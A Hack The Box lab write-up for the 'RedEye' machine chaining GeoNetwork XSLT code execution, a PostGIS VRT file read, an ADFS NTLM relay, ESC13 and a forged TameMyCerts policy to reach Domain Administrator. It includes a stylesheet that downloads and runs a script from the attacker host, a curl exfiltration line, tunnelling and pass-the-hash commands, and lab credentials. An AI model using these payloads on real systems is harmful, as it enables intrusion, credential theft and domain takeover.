# HTB RedEye — Full Write-up

**Target:** `10.129.61.222`  
**Domain:** `airways.htb` / NetBIOS `AIRWAYS`  
**Internal hosts:** `DC01 192.168.100.1`, `GN01 192.168.100.2`, `WKSTN01 192.168.100.3`  
**Flags:**

- User: `26dff5ee3ed9e5a9b35beda6f35106e0`
- Root: `259e6150dbfa1b9835abcd9486db53f9`

---

## Executive Summary

RedEye is a multi-stage Active Directory scenario. The external attack surface is a GeoNetwork instance on `geo.airways.htb`. An authenticated user can upload a malicious XSLT formatter, and GeoNetwork's Saxon processor executes Java extension functions from the stylesheet. That gives code execution as the `geonetwork` service account on the internal host `GN01` (`192.168.100.2`).

From GN01, the internal network contains `DC01` (`192.168.100.1`) and `WKSTN01` (`192.168.100.3`). Two pieces of the internal environment are particularly important:

1. A PostGIS raster import pipeline watches a spool directory. A crafted VRT can point a raster band at an arbitrary local file, and PostGIS `ST_Value()` can then read that file byte by byte. This was used to read `/etc/airport-gis/notify.env`, which contained the Rocket.Chat service account `gabby.t` and its password.
2. Rocket.Chat uses ADFS SAML authentication. A fake ADFS endpoint relayed NTLM authentication from the `aodb-notify` Chrome bot on WKSTN01 to the real ADFS server and captured the resulting `MSISAuth` cookies. Replaying those cookies yielded Owen's Rocket.Chat session, whose private messages contained Isabel's temporary password.

Isabel's account was a member of `GP Management`, which could enroll in the `GroupPolicy_Audit` certificate template. That template is vulnerable to **ESC13**: its issuance policy is linked to the `GPO-Auditors` group, so the issued certificate contains the group's SID and grants that group membership through Kerberos. `GPO-Auditors` had `WRITE_PROP GP-Link` on `OU=IT`, but the more direct route to Domain Admin was on DC01 itself.

On DC01, `C:\PolicyFiles` — the TameMyCerts policy directory — was writable by `BUILTIN\Users`. A malicious TameMyCerts policy for the `User` certificate template removed Isabel's SANs, added only `Administrator@airways.htb`, and injected a custom `1.3.6.1.4.1.311.25.2` SID extension containing Administrator's RID 500. The resulting certificate passed PKINIT as Administrator, yielding a TGT and Administrator's NT hash. The root flag was then read from `C:\Users\Administrator\Desktop\root.txt` over SMB.

---

## Attack Chain at a Glance

```text
Internet
  └─ GeoNetwork 4.4.11 (10.129.61.222:80)
       └─ XSLT formatter upload → RCE as geonetwork on GN01 (192.168.100.2)
            └─ Internal pivot (192.168.100.0/24)
                 ├─ PostGIS VRT arbitrary file read
                 │    └─ /etc/airport-gis/notify.env → gabby.t / Rocket.Chat
                 ├─ ADFS NTLM relay
                 │    └─ Owen's Rocket.Chat session → Isabel temp password
                 ├─ ESC13 GroupPolicy_Audit
                 │    └─ GPO-Auditors → DC01 RDP access
                 └─ TameMyCerts policy abuse on DC01
                      └─ Administrator certificate → root.txt
```

---

## 1. External Enumeration

### 1.1 Port Scan

```bash
nmap -Pn -p- --min-rate 3000 -T4 10.129.61.222
```

Open ports:

```text
22/tcp   open  ssh
80/tcp   open  http
443/tcp  open  https
3000/tcp open  http
```

Service detection showed:

- `80/tcp` — nginx redirecting to `http://geo.airways.htb/`
- `443/tcp` — likely ADFS / HTTPS
- `3000/tcp` — nginx redirecting to `https://10.129.61.222:3000/`

### 1.2 Hosts File

```bash
cat >> /etc/hosts <<'EOF'
10.129.61.222 geo.airways.htb
10.129.61.222 chat.airways.htb
10.129.61.222 sts.airways.htb
EOF
```

The GeoNetwork application was reachable at:

```text
http://geo.airways.htb/geonetwork
```

---

## 2. Initial Foothold — GeoNetwork Formatter Upload RCE

### 2.1 Vulnerability

GeoNetwork 4.4.11 allows users with the `UserAdmin` authority to upload XSLT formatters:

```text
POST /{portal}/api/formatters
```

The uploaded ZIP must contain a root-level `view.xsl`. GeoNetwork uses Saxon to apply the stylesheet to metadata records. Saxon's Java extension functions are available, so a stylesheet can call `java.lang.Runtime` and execute commands.

The relevant source is `FormatterAdminApi.addFormatter()`:

```java
@RequestMapping(
    method = RequestMethod.POST,
    value = "/{portal}/api/formatters",
    produces = {MediaType.APPLICATION_JSON_VALUE})
public void addFormatter(@RequestParam("file") MultipartFile[] file) throws Exception {
    ...
}
```

The formatter is triggered with:

```text
GET /{portal}/api/records/{metadataUuid}/formatters/{formatterId}
```

### 2.2 Malicious `view.xsl`

The ZIP contained a `view.xsl` with a Saxon Java extension call:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<xsl:stylesheet version="1.0"
  xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:java="java:java.lang.Runtime">
  <xsl:template match="/">
    <html><body>RCE</body></html>
    <xsl:value-of select="java:exec(java:getRuntime(),
      'curl -s http://10.10.14.162:8000/probe2.sh -o /tmp/probe2.sh')"/>
    <xsl:value-of select="java:exec(java:getRuntime(),
      'sh /tmp/probe2.sh')"/>
  </xsl:template>
</xsl:stylesheet>
```

`probe2.sh` collected identity and tooling information and exfiltrated it over HTTP:

```bash
#!/bin/bash
{
  echo "ID:$(id)"
  echo "PATH:$PATH"
  for t in bash sh nc ncat python3 perl socat curl wget busybox timeout; do
    printf '%s=' "$t"; command -v "$t" || echo missing
  done
  ls -l /bin/bash /bin/sh /usr/bin/nc /usr/bin/python3 2>&1
  cat /etc/os-release 2>/dev/null | head -3
} > /tmp/probe2.out 2>&1
curl -s --data-binary @/tmp/probe2.out http://10.10.14.162:8001/probe2
```

### 2.3 Upload and Trigger

After authenticating to GeoNetwork and saving the session cookies, the upload was performed with the CSRF token:

```bash
TOKEN=$(awk '$6=="XSRF-TOKEN"{print $7}' cookies.txt)

curl -s -b cookies.txt \
  -H "X-XSRF-TOKEN: $TOKEN" \
  -H "Accept: application/json" \
  -F "file=@pwn.zip" \
  "http://geo.airways.htb/geonetwork/srv/api/formatters"
```

The formatter name is derived from the ZIP filename. `pwn.zip` produced the formatter `pwn`. Triggering it:

```bash
curl -s -b cookies.txt \
  "http://geo.airways.htb/geonetwork/srv/api/records/b8c9d0e1-cdef-0123-4567-888888888888/formatters/pwn"
```

The record UUID above was the test record used; any viewable metadata record works.

### 2.4 Confirmation

The exfiltrated output confirmed execution as the GeoNetwork service account:

```text
uid=999(geonetwork) gid=989(geonetwork) groups=989(geonetwork)
PRETTY_NAME="Debian GNU/Linux 13 (trixie)"
```

At this point we had a shell on GN01 and could reach the internal network.

---

## 3. Internal Recon and Pivot

### 3.1 Internal Network

GN01 had two interfaces:

- External: `10.129.61.222`
- Internal: `192.168.100.2`

Internal DNS and port scanning identified:

| Host | IP | Notes |
|---|---|---|
| DC01 | `192.168.100.1` | Domain controller, DNS, LDAP, Kerberos, SMB, ADFS, AD CS |
| GN01 | `192.168.100.2` | GeoNetwork / Rocket.Chat / pivot host |
| WKSTN01 | `192.168.100.3` | Workstation, RDP, SMB, Notify bot |

Key DNS names:

```text
dc01.airways.htb   → 192.168.100.1
wkstn01.airways.htb → 192.168.100.3
chat.airways.htb   → 192.168.100.2
sts.airways.htb    → 192.168.100.1
```

### 3.2 Tunnels

GN01 was used as a jump host. Reverse SSH tunnels exposed the internal services on Kali:

```bash
# WKSTN01
ssh -p 8005 -i /tmp/tunnelkey -N \
  -R 4455:192.168.100.3:445 \
  -R 13389:192.168.100.3:3389 \
  -R 1135:192.168.100.3:135 \
  kali@10.10.14.162

# DC01
ssh -p 8005 -i /tmp/tunnelkey -N \
  -R 1389:192.168.100.1:389 \
  -R 1636:192.168.100.1:636 \
  -R 1445:192.168.100.1:445 \
  -R 2135:192.168.100.1:135 \
  kali@10.10.14.162

# DC01 RDP
ssh -p 8005 -i /tmp/tunnelkey -N \
  -R 13390:192.168.100.1:3389 \
  kali@10.10.14.162
```

A SOCKS5 proxy was also set up on GN01 and reversed to Kali for tools that needed full network access:

```bash
ssh -p 8005 -i /tmp/tunnelkey -N -R 1080:127.0.0.1:1080 kali@10.10.14.162
```

---

## 4. PostGIS VRT Arbitrary File Read

### 4.1 Database Access

The GeoNetwork application used PostgreSQL/PostGIS. The database credentials were recovered from the application configuration:

```text
gn_app : Gn_Sp4tial2026!ha
database: geonetwork_db
```

A first query confirmed the GIS schema and an existing raster table:

```sql
select current_user, current_database();
-- gn_app | geonetwork_db

select table_schema||'.'||table_name
from information_schema.tables
where table_schema='gis';
-- gis.noise_contour_2026
```

### 4.2 Malicious VRT

The GIS import pipeline watched `/srv/gis/spool/incoming`. The `geonetwork` user could write there. A VRT file was dropped that pointed a raster band at a sensitive local file:

```xml
<VRTDataset rasterXSize="323" rasterYSize="1">
  <SRS>EPSG:4326</SRS>
  <VRTRasterBand dataType="Byte" band="1" subClass="VRTRawRasterBand">
    <SourceFilename relativeToVRT="0">/etc/airport-gis/notify.env</SourceFilename>
    <ImageOffset>0</ImageOffset>
    <PixelOffset>1</PixelOffset>
    <LineOffset>323</LineOffset>
    <ByteOrder>LSB</ByteOrder>
  </VRTRasterBand>
</VRTDataset>
```

The importer created the table `gis.rreadenv`. The raster band then exposed the file bytes as pixel values.

### 4.3 Read the File

The file was reconstructed byte by byte with PostGIS:

```sql
WITH r AS (
  SELECT ST_Union(rast) AS rast FROM gis.rreadenv
)
SELECT string_agg(chr((ST_Value(rast,1,x,1))::int), '' ORDER BY x)
FROM r, generate_series(1, ST_Width(rast)) x;
```

### 4.4 Result

The reconstructed `/etc/airport-gis/notify.env` contained:

```text
# aodb-notify - Rocket.Chat publication notice credentials
#
# Service account request AIM-2231 was never approved by ITSEC,
# Replace it once a bot account exists. Last reviewed 2026-09-04 (G. Thompson).
#
RC_URL=https://chat.airways.htb
RC_USER=gabby.t
RC_PASS=behKRZudaZ0!
```

This gave a valid Rocket.Chat service account:

```text
gabby.t : behKRZudaZ0!
```

The VRT/PostGIS trick is a useful reminder that raster import pipelines can become arbitrary file read primitives if an attacker can control the VRT `SourceFilename`.

---

## 5. ADFS NTLM Relay and Rocket.Chat

### 5.1 Rocket.Chat Uses ADFS SAML

Rocket.Chat was exposed at `https://chat.airways.htb:3000`. Its SAML identity provider was ADFS at `https://sts.airways.htb`. Direct password login was not the intended path; the application used SAML, and ADFS supported Windows Integrated Authentication (NTLM).

### 5.2 The Notify Bot

WKSTN01 was running an internal `aodb-notify` service. Its configuration was recovered:

```json
{
  "token": "414729ea98040a0c1d44b10f59bca6fcf35329ac8372217ba298107c60f3995f",
  "sender": "gabby.t",
  "bind": "0.0.0.0",
  "port": 47132,
  "chrome_data": "C:\\Notify\\chrome",
  "reply_delay": [5, 7],
  "reply": [
    "Perfect, reviewing it now, thanks Gabby!",
    "Got it, pulling it up. Appreciate the quick turnaround.",
    "Thanks! Reading through it before I send it up to Ops.",
    "Great, checking it over now.",
    "Cheers, got the link, taking a look."
  ],
  "reply_nolink": [
    "could you drop me the link to the report when you get a sec?",
    "I don't see a link, mind sending it over?",
    "Got your message, but no link came through. Can you resend with the link?",
    "Just need the link to the report itself when it's ready, thanks Gabby."
  ]
}
```

The bot used a Chrome profile at `C:\Notify\chrome` and visited links sent to it in chat. The browser session was authenticated as Owen (`Owen.F`), who had an interactive logon on WKSTN01. The LSASS dump later confirmed Owen's session.

### 5.3 Fake ADFS Relay

A fake ADFS endpoint was run on GN01 at port 8000. It proxied the NTLM negotiation to the real ADFS `/adfs/ls/wia` endpoint and captured the `MSISAuth` cookies from the successful 302 response.

Key relay log:

```text
GET 192.168.100.3 /owen4 cid=False msis=False auth=False
GETMSIS cid=... status=200 msis=True len=1816
GET 192.168.100.3 /?client-request-id=... cid=True msis=True auth=False
GET 192.168.100.3 /?client-request-id=... cid=True msis=True auth=True
MSG type=1 scheme=Negotiate len=40
ADFS type1 status=401 hdr=Negotiate ...
MSG type=3 scheme=Negotiate len=192
ADFS type3 status=302 hdr= body=''
CAPTURED status=302 cookies=['MSISAuth=...', 'MSISAuth1=...', ...]
```

The victim was WKSTN01 (`192.168.100.3`). The bot was induced to visit the fake ADFS URL, causing Chrome to authenticate with Owen's credentials. The relay captured the resulting ADFS cookies.

### 5.4 Replay and Read Chat

The captured cookies were replayed against:

```text
https://sts.airways.htb/adfs/ls/idpinitiatedsignon.aspx
```

The ADFS relying-party form was submitted, producing a SAML assertion for Owen. The SAML assertion was then exchanged with Rocket.Chat's SAML login endpoint to obtain an authenticated Rocket.Chat session.

The `owen_saml.py` and `owen_api.py` scripts automated this flow:

```python
# Replay captured ADFS cookies
s.cookies.set(name, value, domain='sts.airways.htb', path='/adfs')

# Request the IdP-initiated sign-on page
r = s.get('https://sts.airways.htb/adfs/ls/idpinitiatedsignon.aspx')

# Submit the relying-party form and capture SAMLResponse
# POST to the ACS URL

# Exchange the SAML credential token with Rocket.Chat
ws.send(json.dumps({
    'msg': 'method',
    'method': 'login',
    'params': [{'saml': True, 'credentialToken': token}],
    'id': '1'
}))
```

Once authenticated as Owen, the private messages and channels were read. The chat disclosed Isabel's temporary password:

```text
Isabel.O temporary password: ChangeTempP4ss123!
```

The account was then taken over and a known password was set for stable access:

```text
Isabel.O : N3wP@ssw0rd!2026
```

At the same time, Isabel's local administrator membership on WKSTN01 allowed an LSASS dump, which yielded Owen's NTLM hash:

```text
Owen.F : 4cde225bb0df9933dcc7712ea306f84b
```

That local admin access also allowed the user flag to be read from `WKSTN01`:

```text
C:\Users\Administrator\Desktop\user.txt
26dff5ee3ed9e5a9b35beda6f35106e0
```

---

## 6. ESC13 — GPO-Auditors and DC01 RDP

### 6.1 AD CS Enumeration

With Isabel's credentials, AD CS was enumerated:

```bash
certipy-ad find \
  -u 'isabel.o@airways.htb' \
  -p 'N3wP@ssw0rd!2026' \
  -dc-ip 192.168.100.1 \
  -enabled -stdout
```

The interesting template was `GroupPolicy_Audit`:

```text
Template Name        : GroupPolicy_Audit
Client Authentication: True
Enrollee Supplies Subject: False
Enrollment Rights    : AIRWAYS.HTB\GP Management
Issuance Policies    : 1.3.6.1.4.1.311.21.8.11065516...
Linked Groups        : CN=GPO-Auditors,OU=Groups,DC=airways,DC=htb

[!] Vulnerabilities
  ESC13 : Template allows client authentication and issuance policy
          is linked to group 'CN=GPO-Auditors,OU=Groups,DC=airways,DC=htb'.
```

Isabel was a member of `GP Management`, so she could enroll. The template used ECDSA P-256.

### 6.2 Request the ESC13 Certificate

```bash
certipy-ad req \
  -u 'isabel.o@airways.htb' \
  -p 'N3wP@ssw0rd!2026' \
  -dc-ip 192.168.100.1 \
  -ca AIRWAYS-DC01-CA \
  -template GroupPolicy_Audit
```

This produced `isabel.o.pfx`. The certificate's issuance policy OID mapped to the `GPO-Auditors` group, so the PAC of any Kerberos ticket obtained with this certificate would include `GPO-Auditors`.

### 6.3 PKINIT with Rubeus

Certipy's PKINIT implementation only supports RSA private keys, while this certificate used ECDSA. Rubeus was used on the Windows side:

```cmd
Rubeus.exe asktgt /user:isabel.o ^
  /certificate:C:\Temp\isabel.o.pfx ^
  /password: ^
  /domain:airways.htb ^
  /dc:DC01.airways.htb ^
  /outfile:C:\Temp\tgt.kirbi
```

The successful run produced a TGT:

```text
[+] TGT request successful!
[*] Ticket written to C:\Temp\tgt.kirbi
```

The ticket was converted to a ccache for Linux tooling:

```bash
impacket-ticketConverter tgt.kirbi isabel.ccache
```

The resulting `isabel.ccache` contained `GPO-Auditors`. This was verified with `bloodyAD`:

```bash
bloodyAD --host dc01.airways.htb -i 192.168.100.1 \
  -d airways.htb -u isabel.o -k ccache=isabel.ccache \
  get writable
```

Output included:

```text
distinguishedName: OU=IT,OU=Departments,DC=airways,DC=htb
permission: WRITE
```

`GPO-Auditors` had `WRITE_PROP GP-Link` on `OU=IT`. The OU contained users only, not privileged computer objects, so gPLink poisoning was a fallback rather than the direct path to Domain Admin.

### 6.4 RDP to DC01

Isabel was the only member of the local `Remote Desktop Users` group on DC01:

```text
Alias name     Remote Desktop Users
Members
-------------------------------------------------------------------------------
isabel.o
```

The RDP tunnel was started on GN01:

```bash
ssh -p 8005 -i /tmp/tunnelkey -N \
  -R 13390:192.168.100.1:3389 \
  kali@10.10.14.162
```

Connection from Kali:

```bash
xfreerdp /v:127.0.0.1:13390 \
  /u:isabel.o /d:AIRWAYS \
  /p:'N3wP@ssw0rd!2026' \
  /cert:ignore \
  /drive:share,/tmp \
  /shell:'cmd.exe' \
  /size:1280x800
```

The RDP drive mapped `\\tsclient\share` to `/tmp` on Kali. PowerShell scripts were staged there and executed inside the session.

---

## 7. DC01 Enumeration — AD CS and TameMyCerts

### 7.1 Isabel's Privileges

```text
PRIVILEGES INFORMATION
----------------------
SeMachineAccountPrivilege     Add workstations to domain     Disabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled
```

Isabel was not a local administrator on DC01:

```text
Alias name     Administrators
Members
-------------------------------------------------------------------------------
Administrator
Domain Admins
Enterprise Admins
```

### 7.2 CA and Policy Module

The CA was `AIRWAYS-DC01-CA`. The relevant registry values:

```text
HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\AIRWAYS-DC01-CA\PolicyModules
    Active    REG_SZ    TameMyCerts.Policy

...\PolicyModules\TameMyCerts.Policy
    PolicyDirectory    REG_SZ    C:\PolicyFiles
```

CA security:

```text
Allow CA Administrator     BUILTIN\Administrators
Allow Certificate Manager  BUILTIN\Administrators
Allow CA Administrator     AIRWAYS\Domain Admins
Allow Certificate Manager  AIRWAYS\Domain Admins
Allow CA Administrator     AIRWAYS\Enterprise Admins
Allow Certificate Manager  AIRWAYS\Enterprise Admins
Allow Enroll               NT AUTHORITY\Authenticated Users
```

CA backup and `ICertAdmin` operations were denied. Web enrollment was not installed; `/certsrv/` returned 404.

### 7.3 Writable Policy Directory

The TameMyCerts policy directory was writable by ordinary users:

```text
C:\PolicyFiles NT AUTHORITY\SYSTEM:(I)(OI)(CI)(F)
               BUILTIN\Administrators:(I)(OI)(CI)(F)
               BUILTIN\Users:(I)(OI)(CI)(RX)
               BUILTIN\Users:(I)(CI)(AD)
               BUILTIN\Users:(I)(CI)(WD)
               CREATOR OWNER:(I)(OI)(CI)(IO)(F)
```

`AD` allows adding files and `WD` allows writing data. The existing `GroupPolicy_Audit.xml` was read-only, but new policy files could be created. The existing policy showed the expected format:

```xml
<CertificateRequestPolicy xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
  xmlns:xsd="http://www.w3.org/2001/XMLSchema">
  <MinimumKeyLength>256</MinimumKeyLength>
  <MaximumKeyLength>256</MaximumKeyLength>
</CertificateRequestPolicy>
```

The `User` certificate template was enrollable by `Domain Users` and had `Client Authentication`:

```text
Template Name        : User
Client Authentication: True
Enrollee Supplies Subject: False
Enrollment Rights    : AIRWAYS.HTB\Domain Users
```

Because `User` is an online template, the CA normally adds the requester's SID extension. That was the main obstacle.

---

## 8. TameMyCerts Policy Abuse — Administrator Certificate

### 8.1 The Idea

TameMyCerts processes policy XML files named after the certificate template, for example `C:\PolicyFiles\User.xml`. The policy can:

- Modify the subject DN and SAN.
- Remove existing SAN entries.
- Add arbitrary custom certificate extensions.

The `1.3.6.1.4.1.311.25.2` extension is Microsoft's `szOID_NTDS_CA_SECURITY_EXT` — the SID extension used for strong certificate mapping. If a certificate contains Administrator's SID and a `Administrator@airways.htb` UPN, PKINIT maps it to the Administrator account.

The first attempts used `SecurityIdentifierExtension>Remove` with a CSR containing Administrator's SID. That did not work: the directive only removes a SID extension that is present in the *request*, and the CA-generated SID still won. `DirectoryServicesMapping` + `SecurityIdentifierExtension>Add` also did not replace the default SID.

The successful approach was different:

1. Do **not** include `SecurityIdentifierExtension>Remove`.
2. Use `CustomCertificateExtensions` to set the SID OID to Administrator's SID. TameMyCerts applies this after the CA has added the default SID, overwriting it.
3. Remove all existing UPN and RFC822 SAN entries before adding Administrator's, otherwise the certificate contains both Isabel and Administrator UPNs and the KDC returns `KDC_ERR_CLIENT_NAME_MISMATCH`.

### 8.2 The Policy

`C:\PolicyFiles\User.xml`:

```xml
<CertificateRequestPolicy xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
  xmlns:xsd="http://www.w3.org/2001/XMLSchema">
  <OutboundSubject>
    <OutboundSubjectRule>
      <Field>commonName</Field>
      <Value>Administrator</Value>
      <Force>true</Force>
    </OutboundSubjectRule>
    <OutboundSubjectRule>
      <Field>emailAddress</Field>
      <Value>Administrator@airways.htb</Value>
      <Force>true</Force>
    </OutboundSubjectRule>
  </OutboundSubject>

  <OutboundSubjectAlternativeName>
    <!-- Remove Isabel's existing UPN and email SANs -->
    <OutboundSubjectRule>
      <Field>userPrincipalName</Field>
      <Value></Value>
      <Force>true</Force>
    </OutboundSubjectRule>
    <OutboundSubjectRule>
      <Field>rfc822Name</Field>
      <Value></Value>
      <Force>true</Force>
    </OutboundSubjectRule>

    <!-- Add only Administrator's identity -->
    <OutboundSubjectRule>
      <Field>userPrincipalName</Field>
      <Value>Administrator@airways.htb</Value>
      <Force>true</Force>
    </OutboundSubjectRule>
    <OutboundSubjectRule>
      <Field>rfc822Name</Field>
      <Value>Administrator@airways.htb</Value>
      <Force>true</Force>
    </OutboundSubjectRule>
  </OutboundSubjectAlternativeName>

  <CustomCertificateExtensions>
    <CustomCertificateExtension>
      <Oid>1.3.6.1.4.1.311.25.2</Oid>
      <Value>MD2gOwYKKwYBBAGCNxkCAaAtBCtTLTEtNS0yMS04Mjk4MDg5MzYtMjczOTU4NDMwMi02NzAxNDIxODItNTAw</Value>
    </CustomCertificateExtension>
  </CustomCertificateExtensions>
</CertificateRequestPolicy>
```

The base64 value decodes to the DER-encoded SID extension for:

```text
S-1-5-21-829808936-2739584302-670142182-500
```

DER structure:

```text
30 3d
  a0 3b
    06 0a 2b 06 01 04 01 82 37 19 02 01
    a0 2d
      04 2b "S-1-5-21-829808936-2739584302-670142182-500"
```

### 8.3 Force a Policy Reload

TameMyCerts caches policy files. The cache is refreshed only when the file's `LastWriteTimeUtc` is newer than the cached entry:

```csharp
if (_cache.TryGetValue(certificateTemplate, out var cacheEntry) &&
    cacheEntry.LastUpdateUtc.UtcDateTime >= File.GetLastWriteTimeUtc(policyFileName))
{
    return cacheEntry;
}
```

Because the cache entry was newer than a normal file copy, the policy file's timestamp was set into the future to force a reload:

```powershell
Copy-Item \\tsclient\share\User_admin_only.xml C:\PolicyFiles\User.xml -Force
(Get-Item C:\PolicyFiles\User.xml).LastWriteTime = (Get-Date).AddHours(2)
```

### 8.4 Request the Certificate

The request was made as Isabel with a normal 2048-bit RSA key. No SID, UPN, or subject was supplied in the CSR; the TameMyCerts policy supplied the identity:

```bash
certipy-ad req \
  -u 'isabel.o@airways.htb' \
  -p 'N3wP@ssw0rd!2026' \
  -dc-ip 192.168.100.1 \
  -target 192.168.100.1 \
  -target-ip 192.168.100.1 \
  -ca AIRWAYS-DC01-CA \
  -template User \
  -key-size 2048
```

Output:

```text
[*] Request ID is 35
[*] Successfully requested certificate
[*] Got certificate with UPN 'Administrator@airways.htb'
[+] Found SID in security extension: 'S-1-5-21-829808936-2739584302-670142182-500'
[*] Certificate object SID is 'S-1-5-21-829808936-2739584302-670142182-500'
[*] Saving certificate and private key to 'administrator.pfx'
```

Certificate details:

```text
subject: E=Administrator@airways.htb,CN=Administrator,OU=IT,OU=Departments,DC=airways,DC=htb
SAN:     Administrator@airways.htb (UPN), Administrator@airways.htb (email)
SID:     S-1-5-21-829808936-2739584302-670142182-500
EKU:     Client Authentication, Secure Email, Encrypting File System
```

### 8.5 PKINIT as Administrator

```bash
certipy-ad auth \
  -pfx administrator.pfx \
  -username Administrator \
  -domain airways.htb \
  -dc-ip 192.168.100.1
```

Output:

```text
[*] Certificate identities:
[*]     SAN UPN: 'Administrator@airways.htb'
[*]     Security Extension SID: 'S-1-5-21-829808936-2739584302-670142182-500'
[*] Using principal: 'administrator@airways.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@airways.htb':
    aad3b435b51404eeaad3b435b51404ee:c15cb8f78e8d2be4b3abefb3808844c2
```

### 8.6 Read the Root Flag

Using the Administrator NT hash over SMB:

```bash
impacket-smbclient 'AIRWAYS/Administrator@192.168.100.1' \
  -hashes 'aad3b435b51404eeaad3b435b51404ee:c15cb8f78e8d2be4b3abefb3808844c2'
```

Inside the SMB client:

```text
# use C$
# cd Users\Administrator\Desktop
# ls
drw-rw-rw- 0    .
drw-rw-rw- 0    ..
-rw-rw-rw- 282  desktop.ini
-rw-rw-rw- 34   root.txt
# get root.txt
```

Flag:

```text
259e6150dbfa1b9835abcd9486db53f9
```

---

## 9. Why the First TameMyCerts Attempts Failed

| Attempt | Result | Reason |
|---|---|---|
| `SecurityIdentifierExtension>Remove` + CSR containing Administrator SID | Issued cert still had Isabel's SID | The directive removes the SID from the request, not the CA-generated SID. |
| `DirectoryServicesMapping` + `SecurityIdentifierExtension>Add` | Issued cert still had Isabel's SID | The mapped SID did not replace the CA's default SID. |
| `CustomCertificateExtensions` with SID 500, no SAN removal | Cert had both Isabel and Administrator UPNs | KDC returned `KDC_ERR_CLIENT_NAME_MISMATCH` because the first UPN was still Isabel's. |
| `SecurityIdentifierExtension>Remove` + `CustomCertificateExtensions` | Issued cert still had Isabel's SID | The Remove path disabled the SID extension and the CA's default SID was applied afterward. |
| **Custom SID extension + SAN removal, no `Remove` directive** | **Cert had only Administrator UPN and SID 500** | **Successful.** TameMyCerts overwrote the CA's default SID and removed the old SANs. |

The policy cache was also a trap: copying a new `User.xml` over an existing one does not necessarily reload it. Setting the file's `LastWriteTime` into the future forces the cache to refresh.

---

## 10. Remediation

### GeoNetwork

- Upgrade GeoNetwork and review the formatter upload feature.
- Restrict formatter upload to trusted administrators.
- Disable Saxon Java extension functions (`java:`) for untrusted stylesheets.
- Run GeoNetwork with least privilege and isolate it from the internal network.

### PostGIS / GIS Import

- Do not allow untrusted users to write to the GIS spool directory.
- Restrict VRT `SourceFilename` values to approved raster directories.
- Run the importer as a dedicated low-privilege account with no access to application secrets.
- Store service credentials in a secrets manager, not in world-readable environment files.

### ADFS / NTLM

- Enforce Extended Protection for Authentication (EPA) on ADFS.
- Disable NTLM where possible and require Kerberos.
- Enable LDAP signing and channel binding.
- Monitor for NTLM relay patterns and anomalous ADFS authentication.

### AD CS / ESC13

- Audit certificate templates whose issuance policies are linked to security groups.
- Restrict enrollment on privileged templates.
- Treat `GPO-Auditors` and similar groups as privileged.
- Monitor certificate requests for unusual SAN/SID combinations.

### TameMyCerts

- Remove `BUILTIN\Users` write access from `C:\PolicyFiles`.
- Restrict policy files to the CA service account and administrators.
- Disallow `CustomCertificateExtensions` for security-sensitive OIDs such as `1.3.6.1.4.1.311.25.2`.
- Validate that requested SIDs match the authenticated enrollee.
- Monitor changes to policy files and CA configuration.

### General AD Hardening

- Apply the tiered administration model.
- Remove unnecessary RDP access; do not grant `Remote Desktop Users` broadly.
- Protect privileged accounts with `adminCount=1` and monitor ACL changes.
- Rotate credentials exposed in chat, environment files, and LSASS.

---

## Appendix A — Credentials

| Principal | Secret | Source |
|---|---|---|
| `gabby.t` | `behKRZudaZ0!` | `/etc/airport-gis/notify.env` via PostGIS VRT |
| `Owen.F` | NTLM `4cde225bb0df9933dcc7712ea306f84b` | WKSTN01 LSASS dump |
| `Isabel.O` | `N3wP@ssw0rd!2026` (temporary: `ChangeTempP4ss123!`) | Owen's Rocket.Chat private messages |
| `Administrator` | NT `c15cb8f78e8d2be4b3abefb3808844c2` | TameMyCerts forged certificate + PKINIT |
| `WKSTN01$` | NTLM `04f3cd5a08c7fa3419aaaf83e8713e3f` | WKSTN01 LSASS dump |
| `gn_app` (PostgreSQL) | `Gn_Sp4tial2026!ha` | GeoNetwork application configuration |

---

## Appendix B — Key Commands

### GeoNetwork RCE

```bash
# Upload malicious formatter
TOKEN=$(awk '$6=="XSRF-TOKEN"{print $7}' cookies.txt)
curl -s -b cookies.txt \
  -H "X-XSRF-TOKEN: $TOKEN" \
  -H "Accept: application/json" \
  -F "file=@pwn.zip" \
  "http://geo.airways.htb/geonetwork/srv/api/formatters"

# Trigger
curl -s -b cookies.txt \
  "http://geo.airways.htb/geonetwork/srv/api/records/b8c9d0e1-cdef-0123-4567-888888888888/formatters/pwn"
```

### PostGIS VRT Read

```bash
export PGPASSWORD='Gn_Sp4tial2026!ha'
psql -h localhost -U gn_app -d geonetwork_db -Atc \
  "WITH r AS (SELECT ST_Union(rast) AS rast FROM gis.rreadenv)
   SELECT string_agg(chr((ST_Value(rast,1,x,1))::int), '' ORDER BY x)
   FROM r, generate_series(1, ST_Width(rast)) x;"
```

### ESC13

```bash
certipy-ad find -u 'isabel.o@airways.htb' -p 'N3wP@ssw0rd!2026' \
  -dc-ip 192.168.100.1 -enabled -stdout

certipy-ad req -u 'isabel.o@airways.htb' -p 'N3wP@ssw0rd!2026' \
  -dc-ip 192.168.100.1 -ca AIRWAYS-DC01-CA -template GroupPolicy_Audit
```

```cmd
Rubeus.exe asktgt /user:isabel.o /certificate:C:\Temp\isabel.o.pfx ^
  /password: /domain:airways.htb /dc:DC01.airways.htb /outfile:C:\Temp\tgt.kirbi
```

### TameMyCerts

```powershell
Copy-Item \\tsclient\share\User_admin_only.xml C:\PolicyFiles\User.xml -Force
(Get-Item C:\PolicyFiles\User.xml).LastWriteTime = (Get-Date).AddHours(2)
```

```bash
certipy-ad req -u 'isabel.o@airways.htb' -p 'N3wP@ssw0rd!2026' \
  -dc-ip 192.168.100.1 -target 192.168.100.1 -target-ip 192.168.100.1 \
  -ca AIRWAYS-DC01-CA -template User -key-size 2048

certipy-ad auth -pfx administrator.pfx -username Administrator \
  -domain airways.htb -dc-ip 192.168.100.1
```

### Root Flag

```bash
impacket-smbclient 'AIRWAYS/Administrator@192.168.100.1' \
  -hashes 'aad3b435b51404eeaad3b435b51404ee:c15cb8f78e8d2be4b3abefb3808844c2'
```

```text
# use C$
# cd Users\Administrator\Desktop
# get root.txt
```

---

